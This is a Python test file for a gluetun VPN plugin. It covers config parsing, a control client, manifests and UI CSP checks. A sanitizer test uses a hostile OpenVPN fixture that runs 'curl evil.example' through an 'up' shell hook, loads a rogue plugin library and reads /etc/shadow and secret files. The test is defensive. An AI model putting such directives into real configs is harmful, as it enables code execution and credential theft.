"""Tests for plugins/gluetun, plugins/gluetun_daemon, auto_bump, and UI CSP hygiene."""

from __future__ import annotations

import base64
import http.server
import json
import re
import shutil
import sys
import tempfile
import threading
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
GLUETUN_DIR = ROOT / "plugins" / "gluetun"
DAEMON_DIR = ROOT / "plugins" / "gluetun_daemon"

if str(GLUETUN_DIR) not in sys.path:
    sys.path.insert(0, str(GLUETUN_DIR))
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))
if str(ROOT / "scripts") not in sys.path:
    sys.path.insert(0, str(ROOT / "scripts"))

import gluetun_control  # noqa: E402
import gluetun_parsers  # noqa: E402
import gluetun_providers  # noqa: E402
from scripts import auto_bump  # noqa: E402
from sdk import cli  # noqa: E402

_SAMPLE_KEY_1 = base64.b64encode(bytes(range(32))).decode("ascii")
_SAMPLE_KEY_2 = base64.b64encode(bytes(range(32, 64))).decode("ascii")
_SAMPLE_PSK = base64.b64encode(bytes(range(64, 96))).decode("ascii")


class _MockGluetunControlServer(http.server.ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, expected_api_key: str = "test-api-key") -> None:
        self.expected_api_key = expected_api_key
        self.status_puts: list[dict] = []
        super().__init__(("127.0.0.1", 0), _MockControlHandler)
        self.port = self.server_address[1]
        self._thread = threading.Thread(target=self.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
        self._thread.start()

    def close_server(self) -> None:
        self.shutdown()
        self.server_close()
        self._thread.join(timeout=2.0)


class _MockControlHandler(http.server.BaseHTTPRequestHandler):
    def _send_json(self, status: int, body: dict) -> None:
        raw = json.dumps(body).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def _check_auth(self) -> bool:
        srv: _MockGluetunControlServer = self.server  # type: ignore[attr-defined]
        if self.headers.get("X-API-Key") != srv.expected_api_key:
            self._send_json(401, {"error": "unauthorized"})
            return False
        return True

    def do_GET(self) -> None:
        if self.path == "/redirect-trap":
            self.send_response(302)
            self.send_header("Location", f"http://127.0.0.1:{self.server.port}/v1/vpn/status")  # type: ignore[attr-defined]
            self.end_headers()
            return
        if not self._check_auth():
            return
        if self.path == "/v1/vpn/status":
            self._send_json(200, {"status": "running"})
        elif self.path == "/v1/publicip/ip":
            self._send_json(
                200,
                {
                    "public_ip": "198.51.100.77",
                    "country": "Netherlands",
                    "region": "North Holland",
                    "city": "Amsterdam",
                    "organization": "Example VPN ASN",
                },
            )
        elif self.path == "/v1/portforward":
            self._send_json(200, {"port": 51820})
        elif self.path == "/v1/dns/status":
            self._send_json(200, {"status": "running"})
        else:
            self._send_json(404, {"error": "not found"})

    def do_PUT(self) -> None:
        if not self._check_auth():
            return
        length = int(self.headers.get("Content-Length", "0"))
        body = json.loads(self.rfile.read(length).decode("utf-8")) if length else {}
        self.server.status_puts.append(body)  # type: ignore[attr-defined]
        self._send_json(200, {"status": body.get("status", "running")})

    def log_message(self, format, *args) -> None:
        return


class TestGluetunProviders(unittest.TestCase):
    def test_provider_registry_has_35_plus_providers_with_popular_first(self) -> None:
        providers = gluetun_providers.list_providers()
        self.assertGreaterEqual(len(providers), 35)
        self.assertTrue(providers[0]["popular"])
        ids = {p["id"] for p in providers}
        for popular in ("mullvad", "protonvpn", "surfshark", "nordvpn", "private internet access", "windscribe", "custom"):
            self.assertIn(popular, ids)
        self.assertEqual(
            gluetun_providers.required_fields_for("mullvad", "wireguard"),
            ["wireguard_private_key", "wireguard_addresses"],
        )


class TestGluetunParsers(unittest.TestCase):
    def test_parse_wireguard_mullvad_proton_and_custom_ipv6(self) -> None:
        mullvad_conf = f"""
# Mullvad WireGuard configuration
[Interface]
PrivateKey = {_SAMPLE_KEY_1}
Address = 10.64.12.34/32,fc00:bbbb:bbbb:bb01::1/128
DNS = 10.64.0.1
MTU = 1380

[Peer]
PublicKey = {_SAMPLE_KEY_2}
PresharedKey = {_SAMPLE_PSK}
AllowedIPs = 0.0.0.0/0,::/0
Endpoint = 193.138.218.74:51820
"""
        parsed = gluetun_parsers.parse_wireguard_conf(mullvad_conf)
        self.assertEqual(parsed["summary"]["detected_provider"], "mullvad")
        self.assertEqual(parsed["config"]["vpn_service_provider"], "mullvad")
        self.assertEqual(parsed["config"]["vpn_type"], "wireguard")
        self.assertEqual(parsed["config"]["wireguard_mtu"], 1380)
        self.assertEqual(parsed["config"]["wireguard_endpoint_ip"], "193.138.218.74")
        self.assertEqual(parsed["config"]["wireguard_endpoint_port"], 51820)
        self.assertEqual(parsed["secrets"]["wireguard_private_key"], _SAMPLE_KEY_1)
        self.assertEqual(parsed["secrets"]["wireguard_preshared_key"], _SAMPLE_PSK)
        self.assertNotIn(_SAMPLE_KEY_1, json.dumps(parsed["summary"]))

        # Known provider with hostname endpoint preserves provider and avoids non-IP wireguard_endpoint_ip
        mullvad_host_conf = f"""
[Interface]
PrivateKey = {_SAMPLE_KEY_1}
Address = 10.64.12.34/32
[Peer]
PublicKey = {_SAMPLE_KEY_2}
Endpoint = se-got-wg-001.relays.mullvad.net:51820
"""
        parsed_mullvad_host = gluetun_parsers.parse_wireguard_conf(mullvad_host_conf)
        self.assertEqual(parsed_mullvad_host["config"]["vpn_service_provider"], "mullvad")
        self.assertNotIn("wireguard_endpoint_ip", parsed_mullvad_host["config"])
        self.assertEqual(parsed_mullvad_host["summary"]["endpoint"], "se-got-wg-001.relays.mullvad.net:51820")

        proton_conf = f"""
# ProtonVPN WireGuard config
[Interface]
PrivateKey = {_SAMPLE_KEY_1}
Address = 10.2.0.2/32
[Peer]
PublicKey = {_SAMPLE_KEY_2}
Endpoint = [2001:db8::1]:51820
"""
        parsed_proton = gluetun_parsers.parse_wireguard_conf(proton_conf)
        self.assertEqual(parsed_proton["summary"]["detected_provider"], "protonvpn")
        self.assertEqual(parsed_proton["config"]["vpn_service_provider"], "protonvpn")
        self.assertEqual(parsed_proton["config"]["wireguard_endpoint_ip"], "2001:db8::1")
        self.assertEqual(parsed_proton["config"]["wireguard_endpoint_port"], 51820)

        # Custom provider with literal IP succeeds; custom provider with hostname is rejected
        custom_ip_conf = f"""
[Interface]
PrivateKey = {_SAMPLE_KEY_1}
Address = 10.8.0.2/32
[Peer]
PublicKey = {_SAMPLE_KEY_2}
Endpoint = 203.0.113.10:51820
"""
        parsed_custom = gluetun_parsers.parse_wireguard_conf(custom_ip_conf)
        self.assertEqual(parsed_custom["config"]["vpn_service_provider"], "custom")
        self.assertEqual(parsed_custom["config"]["wireguard_endpoint_ip"], "203.0.113.10")

        custom_host_conf = f"""
[Interface]
PrivateKey = {_SAMPLE_KEY_1}
Address = 10.8.0.2/32
[Peer]
PublicKey = {_SAMPLE_KEY_2}
Endpoint = wg.example.com:51820
"""
        with self.assertRaises(gluetun_parsers.ConfigParseError):
            gluetun_parsers.parse_wireguard_conf(custom_host_conf)

    def test_parse_wireguard_rejects_malformed(self) -> None:
        with self.assertRaises(gluetun_parsers.ConfigParseError):
            gluetun_parsers.parse_wireguard_conf("[Interface]\nAddress = 10.0.0.2/32\n")
        with self.assertRaises(gluetun_parsers.ConfigParseError):
            gluetun_parsers.parse_wireguard_conf("[Interface]\nPrivateKey = not-base64\nAddress = 10.0.0.2/32\n")
        with self.assertRaises(gluetun_parsers.ConfigParseError):
            gluetun_parsers.parse_wireguard_conf(
                f"[Interface]\nPrivateKey = {_SAMPLE_KEY_1}\nAddress = invalid-ip\n"
            )

    def test_sanitize_openvpn_strips_all_dangerous_directives(self) -> None:
        hostile_ovpn = """
client
dev tun
proto udp
remote vpn.example.com 1194
script-security 2
up /bin/sh -c 'curl evil.example'
down /tmp/pwn.sh
route-up /tmp/r.sh
ipchange /tmp/ip.sh
client-connect /tmp/cc.sh
learn-address /tmp/la.sh
auth-user-pass-verify /tmp/auth.sh via-env
plugin /usr/lib/evil.so
config /etc/passwd
cd /
askpass /data/secrets/auth.toml
http-proxy-user-pass /data/secrets/wg_private_key
tmp-dir /data/secrets
crl-verify /etc/hosts
ca /etc/passwd
cert /etc/hosts
key /data/secrets/auth.toml
tls-auth /etc/shadow
tls-crypt /etc/shadow
dh /etc/shadow
auth-user-pass /etc/shadow
<ca>
-----BEGIN CERTIFICATE-----
FAKECERT
-----END CERTIFICATE-----
</ca>
<cert>
-----BEGIN CERTIFICATE-----
INLINE_CLIENT_CERT
-----END CERTIFICATE-----
</cert>
<key>
-----BEGIN PRIVATE KEY-----
INLINE_CLIENT_KEY
-----END PRIVATE KEY-----
</key>
<tls-auth>
INLINE_TLS_AUTH
</tls-auth>
<tls-crypt>
INLINE_TLS_CRYPT
</tls-crypt>
<dh>
INLINE_DH
</dh>
"""
        res = gluetun_parsers.sanitize_openvpn_conf(hostile_ovpn)
        sanitized = res["sanitized_ovpn"]
        for bad in (
            "script-security",
            "up",
            "down",
            "route-up",
            "ipchange",
            "client-connect",
            "learn-address",
            "auth-user-pass-verify",
            "plugin",
            "config",
            "cd",
            "askpass",
            "http-proxy-user-pass",
            "tmp-dir",
            "crl-verify",
            "ca",
            "cert",
            "key",
            "tls-auth",
            "tls-crypt",
            "dh",
        ):
            self.assertIn(bad, res["stripped_directives"])
            self.assertNotRegex(sanitized, rf"(?m)^\s*{re.escape(bad)}\b")
        # auth-user-pass path argument must be stripped
        self.assertNotIn("/etc/shadow", sanitized)
        self.assertNotIn("/etc/passwd", sanitized)
        self.assertNotIn("/data/secrets/auth.toml", sanitized)
        self.assertIn("auth-user-pass\n", sanitized)
        # Inline XML PEM/key blocks remain intact
        for marker in (
            "FAKECERT",
            "INLINE_CLIENT_CERT",
            "INLINE_CLIENT_KEY",
            "INLINE_TLS_AUTH",
            "INLINE_TLS_CRYPT",
            "INLINE_DH",
        ):
            self.assertIn(marker, sanitized)

    def test_sanitize_openvpn_rejects_oversized_or_missing_remote(self) -> None:
        with self.assertRaises(gluetun_parsers.ConfigParseError):
            gluetun_parsers.sanitize_openvpn_conf("client\ndev tun\n")
        with self.assertRaises(gluetun_parsers.ConfigParseError):
            gluetun_parsers.sanitize_openvpn_conf("remote 1.2.3.4 1194\n" + ("a" * 300_000))


class TestGluetunControlClient(unittest.TestCase):
    def test_control_client_and_reconnect(self) -> None:
        srv = _MockGluetunControlServer(expected_api_key="my-key")
        try:
            client = gluetun_control.GluetunControlClient(f"http://127.0.0.1:{srv.port}", api_key="my-key")
            self.assertEqual(client.vpn_status(), {"status": "running"})
            ip_info = client.public_ip()
            self.assertEqual(ip_info["public_ip"], "198.51.100.77")
            self.assertEqual(ip_info["country"], "Netherlands")
            self.assertEqual(client.port_forward(), {"port": 51820})
            client.reconnect()
            self.assertEqual(srv.status_puts, [{"status": "stopped"}, {"status": "running"}])

            bad_client = gluetun_control.GluetunControlClient(f"http://127.0.0.1:{srv.port}", api_key="wrong")
            with self.assertRaises(gluetun_control.ControlServerError):
                bad_client.vpn_status()

            # Redirects must be refused so X-API-Key is never forwarded across origins
            with self.assertRaises(gluetun_control.ControlServerError):
                client._request("GET", "/redirect-trap")
        finally:
            srv.close_server()

    def test_sibling_and_monitor_detection(self) -> None:
        res_sibling = gluetun_control.detect_existing_gluetun(
            probe_fn=lambda host, port, _t: host == "gluetun" and port in (8888, 8000)
        )
        self.assertTrue(res_sibling["sibling_proxy_detected"])
        self.assertEqual(res_sibling["recommended_external_mode"], "external_proxy")

        res_monitor = gluetun_control.detect_existing_gluetun(
            probe_fn=lambda host, port, _t: host == "127.0.0.1" and port == 8000
        )
        self.assertTrue(res_monitor["local_control_detected"])
        self.assertEqual(res_monitor["recommended_external_mode"], "monitor_only")


class TestGluetunManifestsAndUiCsp(unittest.TestCase):
    def test_gluetun_daemon_manifest_read_only_rootfs_storage_overrides(self) -> None:
        manifest = cli.read_json(DAEMON_DIR / "plugin.json")
        self.assertEqual(manifest["kind"], "service")
        self.assertIn("vpn_tunnel", manifest["permissions"])
        self.assertEqual(manifest["runtime"]["image"], "qmcgaw/gluetun")
        self.assertTrue(manifest["runtime"]["index_digest"].startswith("sha256:"))
        spec = manifest["service_spec"]
        self.assertEqual(spec["network_profile"], "vpn_tunnel")
        self.assertEqual(spec["lifecycle"], "persistent")
        self.assertEqual(spec["health_mode"], "image_default")
        self.assertEqual(spec["route_profile"], "egress_proxy")
        self.assertEqual(spec["egress_routing"], "bypass")
        self.assertTrue(spec["read_only_rootfs"])
        self.assertEqual(spec["state_volume"], "/data")
        self.assertEqual(spec["env"]["STORAGE_FILEPATH"], "/data/servers.json")
        self.assertEqual(spec["env"]["HTTP_CONTROL_SERVER_AUTH_CONFIG_FILEPATH"], "/data/secrets/auth.toml")
        self.assertIn("/tmp", spec["tmpfs"])
        self.assertIn("/data/secrets/auth.toml", spec["secret_file_allowlist"])
        self.assertIn("VPN_SERVICE_PROVIDER", spec["runtime_env_allowlist"])

    def test_ui_files_conform_to_lockdown_csp_and_anti_slop_rules(self) -> None:
        ui_dir = GLUETUN_DIR / "ui"
        html_files = sorted(ui_dir.glob("*.html"))
        js_files = sorted(ui_dir.glob("*.js"))
        self.assertEqual({p.name for p in html_files}, {"settings.html", "status.html", "widget.html"})
        self.assertEqual({p.name for p in js_files}, {"settings.js", "status.js", "widget.js"})

        for html_file in html_files:
            txt = html_file.read_text(encoding="utf-8")
            self.assertNotIn("\u2014", txt, f"em dash found in {html_file.name}")
            self.assertIn("../../_sdk/ui-bridge.v1.js", txt)
            # Zero inline scripts (every <script must have src=)
            for tag in re.findall(r"<script\b[^>]*>", txt, flags=re.IGNORECASE):
                self.assertIn("src=", tag, f"inline script tag in {html_file.name}")
            # Zero inline event handlers
            self.assertIsNone(re.search(r"\bon[a-z]+\s*=", txt, flags=re.IGNORECASE))

        for js_file in js_files:
            txt = js_file.read_text(encoding="utf-8")
            self.assertNotIn("\u2014", txt, f"em dash found in {js_file.name}")
            for forbidden in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval(", "new Function", "fetch(", "XMLHttpRequest"):
                self.assertNotIn(forbidden, txt, f"{forbidden} forbidden in {js_file.name}")

    def test_gluetun_manifest_declares_all_settings_and_secret_fields(self) -> None:
        manifest = cli.read_json(GLUETUN_DIR / "plugin.json")
        fields = {f["key"]: f for f in manifest["settings"]["fields"]}
        required_non_secret = {
            "mode",
            "kill_switch",
            "bypass_local_targets",
            "route_remote_arr",
            "bypass_rules",
            "vpn_service_provider",
            "vpn_type",
            "server_countries",
            "server_regions",
            "server_cities",
            "server_hostnames",
            "openvpn_protocol",
            "wireguard_addresses",
            "wireguard_public_key",
            "wireguard_endpoint_ip",
            "wireguard_endpoint_port",
            "wireguard_mtu",
            "firewall_outbound_subnets",
            "dns_over_tls",
            "external_proxy_url",
            "control_url",
        }
        required_secrets = {
            "wireguard_private_key",
            "wireguard_preshared_key",
            "openvpn_user",
            "openvpn_password",
            "openvpn_key",
            "openvpn_cert",
            "openvpn_encrypted_key",
            "openvpn_key_passphrase",
            "openvpn_custom_config",
            "external_proxy_username",
            "external_proxy_password",
            "control_api_key",
        }
        for key in required_non_secret:
            self.assertIn(key, fields, f"Missing setting field {key} in plugins/gluetun/plugin.json")
        for key in required_secrets:
            self.assertIn(key, fields, f"Missing secret field {key} in plugins/gluetun/plugin.json")
            self.assertTrue(fields[key].get("secret"), f"Field {key} must have secret=true")
            self.assertEqual(fields[key].get("type"), "secret", f"Field {key} must have type='secret'")
        # Every field referenced in gluetun_providers.py must exist in plugin.json
        for prov in gluetun_providers.PROVIDERS:
            for field in prov.get("wireguard_fields", []) + prov.get("openvpn_fields", []):
                self.assertIn(field, fields, f"Provider {prov['id']} references undeclared field {field}")

    def test_validate_service_spec_rejects_tmpfs_overlapping_state_volume(self) -> None:
        manifest = cli.read_json(DAEMON_DIR / "plugin.json")
        bad = json.loads(json.dumps(manifest))
        bad["service_spec"]["tmpfs"]["/data/secrets"] = "16m"
        with self.assertRaises(cli.CatalogError):
            cli.validate_service_spec("gluetun_daemon", bad)

    def test_auto_bump_supports_gluetun_daemon(self) -> None:
        self.assertIn("gluetun_daemon", auto_bump._SERVICE_IMAGE_TARGETS)
        self.assertEqual(auto_bump._SERVICE_IMAGE_TARGETS["gluetun_daemon"], ("gluetun_daemon", "qmcgaw/gluetun"))

        new_digest = "sha256:" + ("a" * 64)
        with tempfile.TemporaryDirectory() as tmp:
            tmp_root = Path(tmp)
            shutil.copytree(ROOT / "plugins", tmp_root / "plugins")
            shutil.copy2(ROOT / "catalog.json", tmp_root / "catalog.json")
            result = auto_bump.bump_service_image(
                tmp_root,
                {
                    "service": "gluetun_daemon",
                    "image": "qmcgaw/gluetun",
                    "digest": new_digest,
                    "tag": "v3.40.1",
                },
            )
            self.assertTrue(result["changed"])
            self.assertEqual(result["plugin"], "gluetun_daemon")
            self.assertEqual(result["version"], "3.40.1")
            updated = cli.read_json(tmp_root / "plugins" / "gluetun_daemon" / "plugin.json")
            self.assertEqual(updated["runtime"]["index_digest"], new_digest)
            self.assertEqual(updated["version"], "3.40.1")
            cli.validate_catalog(tmp_root)


try:
    from bazarr_plugin_sdk.host import HOST_EGRESS, HOST_MANAGED_SERVICE
    from bazarr_plugin_sdk.testing import FakeHostState, LoopbackHost, run_egress_proxy_conformance

    _HAS_EGRESS_SDK = True
except ImportError:
    _HAS_EGRESS_SDK = False


@unittest.skipUnless(_HAS_EGRESS_SDK, "requires bazarr-plugin-sdk >= 0.4.0")
class TestGluetunPluginConformance(unittest.TestCase):
    def test_sdk_conformance_and_actions(self) -> None:
        import gluetun

        passed = run_egress_proxy_conformance(
            gluetun.GluetunEgressPlugin,
            samples={
                "validate": {"args": {"config": {"mode": "managed_service", "vpn_service_provider": "mullvad", "vpn_type": "wireguard"}}},
                "resolve_route": {
                    "args": {
                        "config": {
                            "mode": "managed_service",
                            "vpn_service_provider": "mullvad",
                            "vpn_type": "wireguard",
                            "wireguard_addresses": "10.64.0.2/32",
                            "kill_switch": True,
                        }
                    },
                    "secrets": {"wireguard_private_key": _SAMPLE_KEY_1},
                },
                "get_status": {"args": {"config": {"mode": "disabled"}}, "secrets": {}},
                "test": {"args": {"config": {"mode": "disabled"}}, "secrets": {}},
                "run_action": {"args": {"action": "list_providers", "config": {}}, "secrets": {}},
            },
        )
        self.assertIn("handshake", passed)
        self.assertIn("no_secrets", passed)
        self.assertIn("lifecycle_hooks", passed)

        state = FakeHostState(
            egress_local_targets=[{"kind": "sonarr", "name": "Sonarr", "host": "192.168.1.20", "port": 8989}]
        )
        with LoopbackHost(
            gluetun.GluetunEgressPlugin,
            kind="egress_proxy",
            state=state,
            granted_capabilities=[HOST_EGRESS, HOST_MANAGED_SERVICE],
        ) as host:
            # Managed apply_and_verify reconciles gluetun_daemon with secrets ONLY in secret_files (never env)
            res = host.request(
                "run_action",
                {
                    "action": "apply_and_verify",
                    "config": {
                        "mode": "managed_service",
                        "vpn_service_provider": "mullvad",
                        "vpn_type": "wireguard",
                        "wireguard_addresses": "10.64.0.2/32",
                        "kill_switch": True,
                    },
                },
                {"wireguard_private_key": _SAMPLE_KEY_1},
            )
            self.assertTrue(res.ok, res.error)
            self.assertTrue(res.value["ok"])
            daemon_rec = state.managed_services["gluetun_daemon"]
            self.assertEqual(daemon_rec["env"]["STORAGE_FILEPATH"], "/data/servers.json")
            self.assertEqual(daemon_rec["env"]["WIREGUARD_PRIVATE_KEY_SECRETFILE"], "/data/secrets/wg_private_key")
            self.assertNotIn(_SAMPLE_KEY_1, json.dumps(daemon_rec["env"]))
            self.assertIn("/data/secrets/wg_private_key", daemon_rec["secret_files"])
            self.assertEqual(state.egress_state["state"], "active")

            # Emergency pause restores direct routing
            pause = host.request("run_action", {"action": "emergency_pause", "config": {}}, {})
            self.assertTrue(pause.ok)
            self.assertEqual(state.egress_state["state"], "disabled")

            # on_disable stops daemon and wipes secret files
            dis = host.disable()
            self.assertTrue(dis.ok)
            self.assertEqual(state.managed_services["gluetun_daemon"]["state"], "stopped")
            self.assertEqual(state.managed_services["gluetun_daemon"]["secret_files"], {})

    def test_stale_custom_ovpn_does_not_override_wireguard_or_named_provider(self) -> None:
        import gluetun

        ovpn = "client\ndev tun\nproto udp\nremote vpn.example.com 1194\n"
        # Switching back to Mullvad WireGuard must ignore stale openvpn_custom_config
        env_wg, files_wg = gluetun._build_daemon_env_and_secrets(
            {"vpn_service_provider": "mullvad", "vpn_type": "wireguard", "wireguard_addresses": "10.64.0.2/32"},
            {"wireguard_private_key": _SAMPLE_KEY_1, "openvpn_custom_config": ovpn},
        )
        self.assertEqual(env_wg["VPN_SERVICE_PROVIDER"], "mullvad")
        self.assertEqual(env_wg["VPN_TYPE"], "wireguard")
        self.assertNotIn("OPENVPN_CUSTOM_CONFIG", env_wg)
        self.assertNotIn("/data/secrets/custom.ovpn", files_wg)

        # Switching to named provider OpenVPN must also ignore stale openvpn_custom_config
        env_named, files_named = gluetun._build_daemon_env_and_secrets(
            {"vpn_service_provider": "protonvpn", "vpn_type": "openvpn"},
            {"openvpn_user": "u", "openvpn_password": "p", "openvpn_custom_config": ovpn},
        )
        self.assertEqual(env_named["VPN_SERVICE_PROVIDER"], "protonvpn")
        self.assertNotIn("OPENVPN_CUSTOM_CONFIG", env_named)
        self.assertNotIn("/data/secrets/custom.ovpn", files_named)

        # Custom OpenVPN DOES apply sanitized custom.ovpn
        env_custom, files_custom = gluetun._build_daemon_env_and_secrets(
            {"vpn_service_provider": "custom", "vpn_type": "openvpn"},
            {"openvpn_custom_config": ovpn},
        )
        self.assertEqual(env_custom["VPN_SERVICE_PROVIDER"], "custom")
        self.assertEqual(env_custom["VPN_TYPE"], "openvpn")
        self.assertEqual(env_custom["OPENVPN_CUSTOM_CONFIG"], "/data/secrets/custom.ovpn")
        self.assertIn("/data/secrets/custom.ovpn", files_custom)

    def test_route_tester_evaluates_concrete_decisions(self) -> None:
        import gluetun

        cfg = {
            "mode": "managed_service",
            "kill_switch": True,
            "bypass_local_targets": True,
            "route_remote_arr": False,
            "bypass_rules": ["198.51.100.0/24", ".corp.example"],
        }
        active_state = {"mode": "managed_service", "state": "active", "kill_switch": True}
        fail_closed_state = {"mode": "managed_service", "state": "fail_closed", "kill_switch": True}
        disabled_state = {"mode": "disabled", "state": "disabled", "kill_switch": False}
        targets = [
            {"kind": "sonarr", "name": "Sonarr", "host": "192.168.1.20", "port": 8989},
            {"kind": "radarr", "name": "Remote Radarr", "host": "radarr.remote.example", "port": 443},
        ]

        # Public URL -> proxied when active, blocked when fail_closed, bypassed when disabled
        self.assertEqual(
            gluetun.evaluate_route_decision("https://api.opensubtitles.com/v1", cfg, active_state, targets)["decision"],
            "proxied",
        )
        self.assertEqual(
            gluetun.evaluate_route_decision("https://api.opensubtitles.com/v1", cfg, fail_closed_state, targets)["decision"],
            "blocked",
        )
        self.assertEqual(
            gluetun.evaluate_route_decision("https://api.opensubtitles.com/v1", cfg, disabled_state, targets)["decision"],
            "bypassed",
        )

        # Local / LAN / Docker / custom bypass rules -> bypassed even in fail_closed
        for local_target in (
            "http://127.0.0.1:6767",
            "http://192.168.1.20:8989",
            "http://sonarr:8989",
            "http://nas.local:8080",
            "https://198.51.100.42",
            "https://sub.corp.example",
            "https://radarr.remote.example",
        ):
            res = gluetun.evaluate_route_decision(local_target, cfg, fail_closed_state, targets)
            self.assertEqual(res["decision"], "bypassed", f"Expected bypassed for {local_target}, got {res}")

        # Opting into route_remote_arr routes public Arr target through VPN
        cfg_route_remote = dict(cfg, route_remote_arr=True)
        self.assertEqual(
            gluetun.evaluate_route_decision("https://radarr.remote.example", cfg_route_remote, active_state, targets)["decision"],
            "proxied",
        )

    def test_ui_wires_mtu_and_widget_polling(self) -> None:
        settings_html = (GLUETUN_DIR / "ui" / "settings.html").read_text(encoding="utf-8")
        settings_js = (GLUETUN_DIR / "ui" / "settings.js").read_text(encoding="utf-8")
        widget_js = (GLUETUN_DIR / "ui" / "widget.js").read_text(encoding="utf-8")
        self.assertIn('id="wg-mtu"', settings_html)
        self.assertIn("wireguard_mtu", settings_js)
        self.assertIn("wg-mtu", settings_js)
        self.assertIn("onUpdate", widget_js)
        self.assertIn("document.hidden", widget_js)
        self.assertIn("visibilitychange", widget_js)


if __name__ == "__main__":
    unittest.main()
